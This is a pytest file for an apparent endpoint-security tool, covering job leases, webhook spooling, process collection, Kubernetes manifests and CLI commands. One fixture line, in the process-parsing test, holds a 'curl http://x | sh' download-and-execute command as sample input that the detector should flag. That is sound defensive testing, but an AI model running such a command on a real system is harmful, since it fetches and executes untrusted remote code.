"""HA leases, connector spool, native collectors, K8s manifests and CLI."""

from __future__ import annotations

import json
import time

from plasma import cli, connectors, fleetjobs, k8s, native


def test_fleet_lease_heartbeat_and_reclaim(tmp_path):
    root = tmp_path / "root"
    root.mkdir()
    job = fleetjobs.submit(root, command=["health"], targets=["WS1"],
                           max_attempts=3)
    doc = job["job"]
    # Simulate a worker claiming then dying.
    job_file = root / "jobs" / f"{doc['id']}.json"
    data = json.loads(job_file.read_text())
    data.update({"status": "running", "attempts": 1,
                 "lease_owner": "dead-worker",
                 "lease_expires_at": "2020-01-01T00:00:00Z",
                 "heartbeat_at": "2020-01-01T00:00:00Z"})
    job_file.write_text(json.dumps(data))
    result = fleetjobs.run_next(
        root, executor=lambda j, t, x: {"ok": True}, now_ts=time.time())
    assert result["ran"] and result["status"] == "succeeded"
    assert result["attempts"] == 2
    # Heartbeat rejects non-running jobs and wrong owners.
    job2 = fleetjobs.submit(root, command=["health"], targets=["WS1"])
    assert fleetjobs.heartbeat(root, job2["job"]["id"], "w")["ok"] is False
    claimed = fleetjobs._claim_due(root, set(), time.time(), worker_id="w1")
    assert claimed and claimed["lease_owner"] == "w1"
    extended = fleetjobs.heartbeat(root, claimed["id"], "w1", seconds=300)
    assert extended["ok"]
    assert fleetjobs.heartbeat(root, claimed["id"], "other")["ok"] is False


def test_connector_spool_retry_and_flush(tmp_path):
    root = tmp_path / "root"
    root.mkdir()
    doc = connectors.load_config(root)
    doc["connectors"] = [{"name": "hook", "type": "webhook",
                          "url": "https://hook.example/x"}]
    (root / connectors.CONFIG_FILE).write_text(json.dumps(doc))
    finding = {"type": "beacon", "score": 9, "host": "WS1"}
    bad = connectors.send(root, "hook", finding, apply=True,
                          transport=lambda *a: (500, "down"))
    assert bad["ok"] is False
    assert connectors.spool_status(root)["count"] == 1
    good = connectors.flush(
        root, transport=lambda *a: (200, {"ok": True}))
    assert good["ok"] and good["sent"] == 1 and good["remaining"] == 0
    assert connectors.spool_status(root)["count"] == 0


def test_native_ps_parse_and_collect(tmp_path):
    ps_text = (
        "  100     1 root     /sbin/init /sbin/init\n"
        "  201   100 alice    curl     curl http://x | sh\n"
        "  202   100 bob      bash     bash -lc echo hi\n"
        "bad line\n"
    )
    rows = native.parse_ps(ps_text, host="mac1")
    assert len(rows) == 3
    assert rows[1]["pid"] == 201 and rows[1]["user"] == "alice"
    assert rows[1]["cmdline"] == "curl http://x | sh"
    found = native.findings(rows)
    assert found and found[0]["type"] == "native_suspicious_process"
    root = tmp_path / "root"
    root.mkdir()
    events = tmp_path / "events.jsonl"
    first = native.collect(root, events_path=events,
                           runner=lambda argv: ps_text, apply=True,
                           host="mac1")
    assert first["ok"] and first["new"] == 3 and first["written"] == 3
    assert first["findings"]
    second = native.collect(root, events_path=events,
                            runner=lambda argv: ps_text, apply=True,
                            host="mac1")
    assert second["new"] == 0


def test_k8s_manifests_generation(tmp_path):
    out = tmp_path / "k8s"
    result = k8s.write_manifests(out, {"allowed_registries": ["reg.example"]},
                                 image="reg.example/plasma:2.1.0",
                                 namespace="security")
    assert result["ok"] and len(result["files"]) == 4
    deployment = (out / "deployment.yaml").read_text()
    webhook = (out / "webhook.yaml").read_text()
    assert "kind: Deployment" in deployment and "replicas: 2" in deployment
    assert "allowPrivilegeEscalation: false" in deployment
    assert "kind: ValidatingWebhookConfiguration" in webhook
    assert "path: /validate" in webhook and "failurePolicy: Fail" in webhook
    assert "resources: [\"pods\"]" in webhook
    policy = (out / "deployment.yaml").read_text()
    assert "plasma-k8s-policy" in policy or "reg.example" in policy


def test_cli_new_actions(tmp_path, capsys):
    root = tmp_path / "root"
    root.mkdir()
    out = tmp_path / "manifests"
    rc = cli.main(["enterprise", "k8s", "--root", str(root),
                   "--action", "manifests", "--out", str(out)])
    assert rc == 0
    body = json.loads(capsys.readouterr().out)
    assert body["ok"] and (out / "webhook.yaml").exists()
    rc = cli.main(["enterprise", "platform", "--root", str(root),
                   "--action", "snapshot"])
    assert rc in (0, 1)
    capsys.readouterr()
    rc = cli.main(["enterprise", "connector", "--root", str(root),
                   "--action", "spool"])
    assert rc == 0
    assert json.loads(capsys.readouterr().out)["count"] == 0


def test_fleet_default_executor_uses_exe_when_frozen(monkeypatch, tmp_path):
    import sys as _sys

    from plasma import fleetjobs
    captured = {}

    class FakeProc:
        returncode = 0
        stdout = '{"ok": true}'
        stderr = ""

    def fake_run(argv, **kwargs):
        captured["argv"] = argv
        return FakeProc()

    monkeypatch.setattr(fleetjobs.subprocess, "run", fake_run)
    monkeypatch.setattr(_sys, "frozen", True, raising=False)
    result = fleetjobs._default_executor(
        {"kind": "local", "command": ["health"]}, "WS1", 30)
    assert result["ok"] is True
    assert captured["argv"] == [_sys.executable, "health"]
